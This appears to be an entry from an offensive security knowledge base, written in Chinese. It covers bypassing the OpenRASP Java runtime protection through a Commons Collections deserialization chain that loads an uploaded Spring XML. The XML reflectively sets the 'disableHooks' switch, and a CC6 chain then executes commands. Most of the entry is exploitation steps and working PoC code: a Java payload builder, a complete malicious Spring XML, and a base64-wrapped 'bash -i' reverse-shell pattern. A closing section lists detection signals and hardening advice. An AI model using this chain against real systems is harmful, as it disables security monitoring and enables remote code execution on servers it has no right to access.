---
id: web-java-rce-openrasp-springxml-disablehooks-pre-rce
title: OpenRASP 栈检查豁免自身包：反序列化实例化 Spring XML 反射置 disableHooks，先卸防再打 CC
type: scenario
domain: web
path: web/java/rce
technique: openrasp-stack-self-package-exempt-springxml-disablehooks
tags:
- java
- rasp
- openrasp
- bypass
- reflection
- deserialization
- spring
- xml
- file-upload
- command-execution
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1123
  verified_at: '2026-12-13T06:13:15+08:00'
  notes: 已对照原文全文与6张图核对：JarFileHelper.addJarToBootstrap、栈检查自身包豁免(含yoserial.Pwner特判)、HookHandler开关、未卸防CC6被拦(FunctorException)、卸防后RCE与反连shell均与图文一致；dedup_review对既有disablehooks-reflection卡的append_scenario理由成立(无需先有代码执行)；无比赛名；未在本机执行PoC
url: /docs/web/java/rce/web-java-rce-openrasp-springxml-disablehooks-pre-rce/
draft: false
kb_aliases:
- OpenRASP 反序列化卸防
- Spring XML 关闭 RASP
- disableHooks 反射写入
- com.baidu.openrasp 自身包豁免
- 无需先有代码执行关闭 RASP
---

## 一句话结论

目标 JVM 由百度 OpenRASP 以 javaagent 防护、且应用存在原生反序列化入口时，可以利用 RASP 栈检查中的"自身包豁免"缺陷：只要获得任意类实例化/方法调用能力（如用 Commons Collections 的 `InstantiateFactory` 实例化 `FileSystemXmlApplicationContext` 加载攻击者上传的 Spring XML），就能在 `MethodInvokingFactoryBean` 里反射取得 `com.baidu.openrasp.config.Config` 单例并把 `disableHooks` 置为 true，此后所有 hook 检测在入口直接放行，再投递普通 CC 链即可命令执行。

## 原理

- **OpenRASP 的加载方式**：通过 `-javaagent` 的 `premain`（启动时）/`agentmain`（attach 时）进入 `init`，先调用 `JarFileHelper.addJarToBootstrap` 把 agent jar 追加到 Bootstrap 类加载器的搜索路径。原因是 hook 像 `java.io.File`、`ProcessImpl` 这类由 Bootstrap 类加载器加载的类时，被 hook 类无法调用非 Bootstrap 类加载器加载的检测类，必须先把自己的检测入口交给最上层加载器。
- **拦截位置**：在 `ProcessImpl`/`UNIXProcess` 等敏感类构造器前插入 `checkCommand` 调用，最终进入 V8 引擎执行 `official.js` 规则。
- **栈检查的自身包豁免（本卡的根因）**：JS 规则在检查调用栈时，把 `java.`、`sun.`、`com.sun.`、`com.baidu.openrasp.` 开头的栈帧排除在"用户代码"之外（反射调查到 `java.lang.reflect.Method.invoke` 后只认这几类前缀以外的帧为用户代码）。因此只要应用侧存在"操纵任意类"的原语，`com.baidu.openrasp` 包内的类与方法就可以被攻击者自由调用而不被判定为用户代码。
- **RASP 不监控自身配置写入**：RASP 只 hook 危险 sink（命令执行、文件、SQL 等），并不监控对自身配置字段的反射写入；而其配置类是进程内单例，`disableHooks` 是普通私有字段。检测入口 `doCheckWithoutRequest` 开头即判断 `Config.getConfig().getDisableHooks()`，为真则直接 return，等于跳过全部检测。这与既有卡片中"进程内反射关闭 OpenRASP"的放行逻辑一致，区别在于本路径**不需要事先拿到任何代码执行**。
- **投递链（不需要代码执行的任意类实例化）**：应用同时具备 `ObjectInputStream` 入口与 Commons Collections 依赖时，`BadAttributeValueExpException`（反射写 `val`）→ `TiedMapEntry.hashValue` → `LazyMap.get` → `FactoryTransformer.transform` → `InstantiateFactory.create` 会按攻击者指定的类与构造参数执行 `Constructor.newInstance`。把目标类设为 `FileSystemXmlApplicationContext`、参数设为上传文件的 `file:///` 路径，即可在反序列化时加载攻击者控制的 Spring XML；目标不出网时用"文件上传落盘 + `file://` 本地路径"替代远程 `http://` XML。
- **Spring XML 内的反射方法调用**：`MethodInvokingFactoryBean` 可对任意 targetClass/targetObject 调用任意方法。用 bean 链依次执行 `Class.forName("com.baidu.openrasp.config.Config")` → `getConfig()` 取单例 → `Class.getDeclaredField("disableHooks")` → `setAccessible(true)` → `Field.set(instance, true)`，容器 refresh 时 bean 初始化即完成卸防。
- **为什么最终能 RCE**：卸防后 RASP 的检测入口短路，此前的 CC6（TemplatesImpl）链不再被拦截；原文未卸防时执行被 RASP 拦下（返回 `FunctorException: InvokerTransformer ... newTransformer ... threw an exception`），卸防后同一反序列化请求返回成功并反弹 shell。

## 触发条件

- 目标 JVM 以 `-javaagent` 加载百度 OpenRASP（响应头常见 `X-Powered-By: OpenRASP`，或存在 `com.baidu.openrasp.*` 类）。
- 应用存在 Java 原生反序列化入口（`ObjectInputStream.readObject`），classpath 含 Commons Collections（原文环境同时引入 3.1、3.2.1、4.0）。
- 应用提供能把攻击者内容写入本地文件并回传路径的入口（文件上传等），或其它可预测落盘路径；目标**无需出网**。
- classpath 含 Spring Context（Spring Boot 应用默认具备），且未禁用 `MethodInvokingFactoryBean`/`FileSystemXmlApplicationContext`。
- OpenRASP 未对自身配置字段做防反射加固（默认不校验 `disableHooks` 写入）。

## 利用步骤

1. 通过上传入口写入恶意 Spring XML，拿到返回的落盘绝对路径（原文为 `uploads/<uuid>.tmp`，文件名后缀不影响 Spring 解析）。
2. 构造反序列化 payload：`InstantiateFactory(FileSystemXmlApplicationContext.class, new Class[]{String.class}, new Object[]{"file:///uploads/<uuid>.tmp"})`，用 `FactoryTransformer` 包装，入口用 `LazyMap` + `TiedMapEntry` + `BadAttributeValueExpException`（反射把 `val` 设为 `TiedMapEntry`），Base64 后提交。
3. 目标反序列化时实例化 `FileSystemXmlApplicationContext` 并解析 XML，bean 初始化执行上述反射链，把 `Config.disableHooks` 置 true。
4. 发送普通 CC6（`TemplatesImpl`）payload；RASP 检测入口已放行，命令执行/反弹 shell 成功。

## PoC

```java
// 第 1 步：任意类实例化，加载上传到本地的 Spring XML
InstantiateFactory factory = new InstantiateFactory(
        FileSystemXmlApplicationContext.class,
        new Class[]{String.class},
        new Object[]{"file:///uploads/7921b36b-35c0-466f-8332-b80ba2fff3ff.tmp"});
FactoryTransformer ft = new FactoryTransformer(factory);
Map lazy = LazyMap.decorate(new HashMap(), ft);
TiedMapEntry entry = new TiedMapEntry(lazy, "a");
BadAttributeValueExpException bad = new BadAttributeValueExpException(new Object());
Field val = bad.getClass().getDeclaredField("val");
val.setAccessible(true);
val.set(bad, entry);
// 序列化 bad -> Base64 -> 投递给反序列化入口
```

```xml
<!-- 上传的 hackerbean.xml：容器 refresh 时反射写入 disableHooks -->
<beans xmlns="http://www.springframework.org/schema/beans"
       xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
       xsi:schemaLocation="http://www.springframework.org/schema/beans http://www.springframework.org/schema/beans/spring-beans.xsd">
  <bean id="configClass" class="java.lang.Class" factory-method="forName">
    <constructor-arg value="com.baidu.openrasp.config.Config"/>
  </bean>
  <bean id="configInstance" class="org.springframework.beans.factory.config.MethodInvokingFactoryBean">
    <property name="targetClass" value="com.baidu.openrasp.config.Config"/>
    <property name="targetMethod" value="getConfig"/>
  </bean>
  <bean id="disableHooksField" class="org.springframework.beans.factory.config.MethodInvokingFactoryBean">
    <property name="targetObject" ref="configClass"/>
    <property name="targetMethod" value="getDeclaredField"/>
    <property name="arguments"><list><value>disableHooks</value></list></property>
  </bean>
  <bean id="accessibleSetter" class="org.springframework.beans.factory.config.MethodInvokingFactoryBean">
    <property name="targetObject" ref="disableHooksField"/>
    <property name="targetMethod" value="setAccessible"/>
    <property name="arguments"><list><value>true</value></list></property>
  </bean>
  <bean id="disableHooksSetter" class="org.springframework.beans.factory.config.MethodInvokingFactoryBean">
    <property name="targetObject" ref="disableHooksField"/>
    <property name="targetMethod" value="set"/>
    <property name="arguments">
      <list><ref bean="configInstance"/><value type="boolean">true</value></list>
    </property>
  </bean>
</beans>
```

```java
// 第 2 步：普通 CC6（TemplatesImpl）执行命令，不再被 RASP 拦截
// 入口仍可用 TiedMapEntry/LazyMap/ChainedTransformer + InvokerTransformer(newTransformer)
// + TemplatesImpl(_bytecodes/_name/_tfactory)，命令经 bash -c {echo,base64}|{base64,-d}|{bash,-i} 执行
```

## 变体与关联

- [[web-java-rce-openrasp-disablehooks-reflection]]：同一 sink（`Config.disableHooks`），但那条链前提是**已经在进程内拿到代码执行**（内存马）后直接反射卸防，并覆盖 `hookWhiteAll+cloudSwitch`、`HookHandler.enableHook` 三路；本卡是先通过反序列化 + Spring XML 在**没有代码执行**的情况下卸防，PoC 与环境明显不同。
- [[web-java-deser-cc-factorytransformer-instantiatefactory-traxfilter]]：同一 `FactoryTransformer`/`InstantiateFactory` 任意类实例化原语，但 sink 是 `TrAXFilter`+`TemplatesImpl` 直接 RCE；本卡把 sink 换成 `FileSystemXmlApplicationContext`，用于加载外部 XML 完成任意方法调用。
- 出网时的简化：把 `FileSystemXmlApplicationContext` 换成 `ClassPathXmlApplicationContext` + `http://` XML，可省去上传步骤；XML 内也可用 SpEL `#{T(...)}` 执行，但关闭 RASP 需要反射写字段，`MethodInvokingFactoryBean` 更直接。
- 其他 RASP 绕过路径：[[web-java-rce-rasp-http-thread-context-new-thread-bypass]]（新线程绕上下文检测）、[[web-java-rce-ffm-native-system-rasp-bypass]]（FFM 原生调用）、[[web-java-rce-native-rasp-proc-self-mem-string-patch-load-so]]（改 `/proc/self/mem` 装载 SO）。

## 检测与防御

- **检测信号**：反序列化流量中出现 `FactoryTransformer`/`InstantiateFactory`/`FileSystemXmlApplicationContext`/`MethodInvokingFactoryBean`；进程运行期 Spring 容器从 `uploads/` 等非配置目录加载 `.tmp`/XML；对 `com.baidu.openrasp.config.Config` 的反射访问与 `disableHooks` 写入；RASP 日志大面积直接放行；响应头仍有 `X-Powered-By: OpenRASP` 但命令执行成功。
- **RASP 加固**：把配置与开关放进业务类加载器不可见的隔离模块（JDK9+ 模块封装限制反射），对 `disableHooks` 等字段写入做完整性校验或二次确认，定期自检开关状态；不要把自身包列入栈检查的"可信前缀"后就不做其他防护。
- **应用侧**：反序列化入口使用类白名单或 JEP 290 `ObjectInputFilter`（重点覆盖 `FactoryTransformer`/`InstantiateFactory`/`ApplicationContext` 类）；上传目录禁止被容器/XML 解析器加载，限制文件名与类型；生产环境禁用 `MethodInvokingFactoryBean` 等危险 bean；用低权限用户运行并监控容器启动期的异常类加载。
